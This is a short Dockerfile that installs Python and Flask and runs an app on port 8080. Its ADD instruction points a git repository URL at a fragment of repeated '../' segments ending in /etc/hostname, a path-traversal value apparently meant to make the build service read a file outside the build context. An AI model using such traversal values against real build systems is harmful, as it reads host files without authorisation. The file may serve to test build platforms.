FROM ubuntu:latest

WORKDIR /app

ADD https://github.com/railwayapp/mono.git#../../../../../../../../../etc/hostname ./a
RUN apt-get update -y && apt-get install -y python3 python3-pip iproute2
RUN pip install flask --break-system-packages
COPY app.py .
EXPOSE 8080
CMD ["python3", "app.py"]
